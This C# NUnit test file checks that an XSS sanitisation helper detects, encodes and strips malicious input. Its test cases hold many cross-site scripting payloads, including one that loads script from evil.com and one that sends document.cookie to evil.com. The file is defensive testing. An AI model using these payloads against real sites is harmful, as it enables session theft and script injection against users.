using NUnit.Framework;
using NUnit.Framework;
using FluentAssertions;
using SafeVault.Utilities;

namespace SafeVault.Tests.SecurityTests;

/// <summary>
/// Tests to verify XSS (Cross-Site Scripting) vulnerabilities have been resolved
/// Ensures input sanitization and validation prevent XSS attacks
/// </summary>
[TestFixture]
public class XssAttackTests
{
    [Test]
    [TestCase("<script>alert('XSS')</script>")]
    [TestCase("<img src=x onerror=alert('XSS')>")]
    [TestCase("<svg onload=alert('XSS')>")]
    [TestCase("javascript:alert('XSS')")]
    [TestCase("<iframe src='javascript:alert(\"XSS\")'></iframe>")]
    [TestCase("<body onload=alert('XSS')>")]
    [TestCase("<input onfocus=alert('XSS') autofocus>")]
    [TestCase("<select onfocus=alert('XSS') autofocus>")]
    [TestCase("<textarea onfocus=alert('XSS') autofocus>")]
    [TestCase("<keygen onfocus=alert('XSS') autofocus>")]
    public void XssHelper_ShouldDetectXssPatterns(string xssInput)
    {
        // Act
        var containsXss = XssHelper.ContainsXssPattern(xssInput);

        // Assert
        containsXss.Should().BeTrue($"XSS pattern should be detected in: {xssInput}");
    }

    [Test]
    [TestCase("Hello World")]
    [TestCase("user@example.com")]
    [TestCase("My Account Details")]
    [TestCase("Password123!")]
    [TestCase("https://example.com")]
    public void XssHelper_ShouldAllowLegitimateContent(string legitimateInput)
    {
        // Act
        var containsXss = XssHelper.ContainsXssPattern(legitimateInput);

        // Assert
        containsXss.Should().BeFalse($"Legitimate content should not be flagged: {legitimateInput}");
    }

    [Test]
    public void HtmlEncode_ShouldEncodeSpecialCharacters()
    {
        // Arrange
        var input = "<script>alert('XSS')</script>";

        // Act
        var encoded = XssHelper.HtmlEncode(input);

        // Assert
        encoded.Should().NotContain("<script>");
        encoded.Should().Contain("&lt;script&gt;");
        encoded.Should().NotContain("</script>");
        encoded.Should().Contain("&lt;&#x2F;script&gt;");
    }

    [Test]
    [TestCase("<", "&lt;")]
    [TestCase(">", "&gt;")]
    [TestCase("\"", "&quot;")]
    [TestCase("'", "&#x27;")]
    [TestCase("&", "&amp;")]
    [TestCase("/", "&#x2F;")]
    public void HtmlEncode_ShouldEncodeIndividualCharacters(string input, string expectedOutput)
    {
        // Act
        var result = XssHelper.HtmlEncode(input);

        // Assert
        result.Should().Be(expectedOutput);
    }

    [Test]
    public void StripHtmlTags_ShouldRemoveAllTags()
    {
        // Arrange
        var input = "<p>Hello <b>World</b></p><script>alert('XSS')</script>";

        // Act
        var result = XssHelper.StripHtmlTags(input);

        // Assert
        result.Should().NotContain("<");
        result.Should().NotContain(">");
        result.Should().Contain("Hello World");
        result.Should().NotContain("script");
    }

    [Test]
    public void SanitizeInput_ShouldRemoveTagsAndEncodeSpecialChars()
    {
        // Arrange
        var input = "<script>alert('XSS')</script>User Input";

        // Act
        var sanitized = XssHelper.SanitizeInput(input);

        // Assert
        sanitized.Should().NotContain("<script>");
        sanitized.Should().NotContain("</script>");
        sanitized.Should().Contain("User Input");
    }

    [Test]
    public void IsInputSafe_ShouldRejectXssAttempts()
    {
        // Arrange
        var xssInputs = new[]
        {
            "<script>alert('XSS')</script>",
            "javascript:void(0)",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "<body onload=alert('test')>"
        };

        foreach (var input in xssInputs)
        {
            // Act
            var isSafe = XssHelper.IsInputSafe(input, out var errorMessage);

            // Assert
            isSafe.Should().BeFalse($"XSS should be detected: {input}");
            errorMessage.Should().Contain("XSS", $"Error message should indicate XSS for: {input}");
        }
    }

    [Test]
    public void JavaScriptEncode_ShouldEscapeAllNonAlphanumeric()
    {
        // Arrange
        var input = "Hello<World>";

        // Act
        var result = XssHelper.JavaScriptEncode(input);

        // Assert
        result.Should().Contain("\\u");
        result.Should().Contain("Hello");
        result.Should().NotContain("<");
        result.Should().NotContain(">");
    }

    [Test]
    [TestCase("<script src='http://evil.com/xss.js'></script>")]
    [TestCase("<img src='x' onerror='fetch(\"http://evil.com?cookie=\"+document.cookie)'>")]
    [TestCase("<iframe src='data:text/html,<script>alert(document.cookie)</script>'></iframe>")]
    [TestCase("<object data='data:text/html,<script>alert(\"XSS\")</script>'></object>")]
    public void IsInputSafe_ShouldBlockAdvancedXssAttempts(string advancedXss)
    {
        // Act
        var isSafe = XssHelper.IsInputSafe(advancedXss, out var errorMessage);

        // Assert
        isSafe.Should().BeFalse($"Advanced XSS should be blocked: {advancedXss}");
        errorMessage.Should().NotBeEmpty();
    }

    [Test]
    public void SanitizeInput_ShouldHandleNestedTags()
    {
        // Arrange
        var input = "<div><script>alert('XSS')</script><p>Text</p></div>";

        // Act
        var result = XssHelper.SanitizeInput(input);

        // Assert
        result.Should().NotContain("<");
        result.Should().NotContain(">");
        result.Should().NotContain("script");
    }

    [Test]
    public void SanitizeInput_ShouldPreserveValidText()
    {
        // Arrange
        var input = "This is a normal text with @email.com and #hashtag";

        // Act
        var result = XssHelper.SanitizeInput(input);

        // Assert
        result.Should().Contain("normal text");
        // Note: @ and # will be encoded for maximum safety
    }

    [Test]
    [TestCase("")]
    [TestCase(null)]
    [TestCase("   ")]
    public void XssHelper_ShouldHandleEmptyInput(string? emptyInput)
    {
        // Act
        var containsXss = XssHelper.ContainsXssPattern(emptyInput);
        var isSafe = XssHelper.IsInputSafe(emptyInput, out _);
        var sanitized = XssHelper.SanitizeInput(emptyInput);

        // Assert
        containsXss.Should().BeFalse("Empty input should not contain XSS");
        isSafe.Should().BeTrue("Empty input should be considered safe");
        sanitized.Should().BeEmpty("Sanitized empty input should be empty");
    }
}
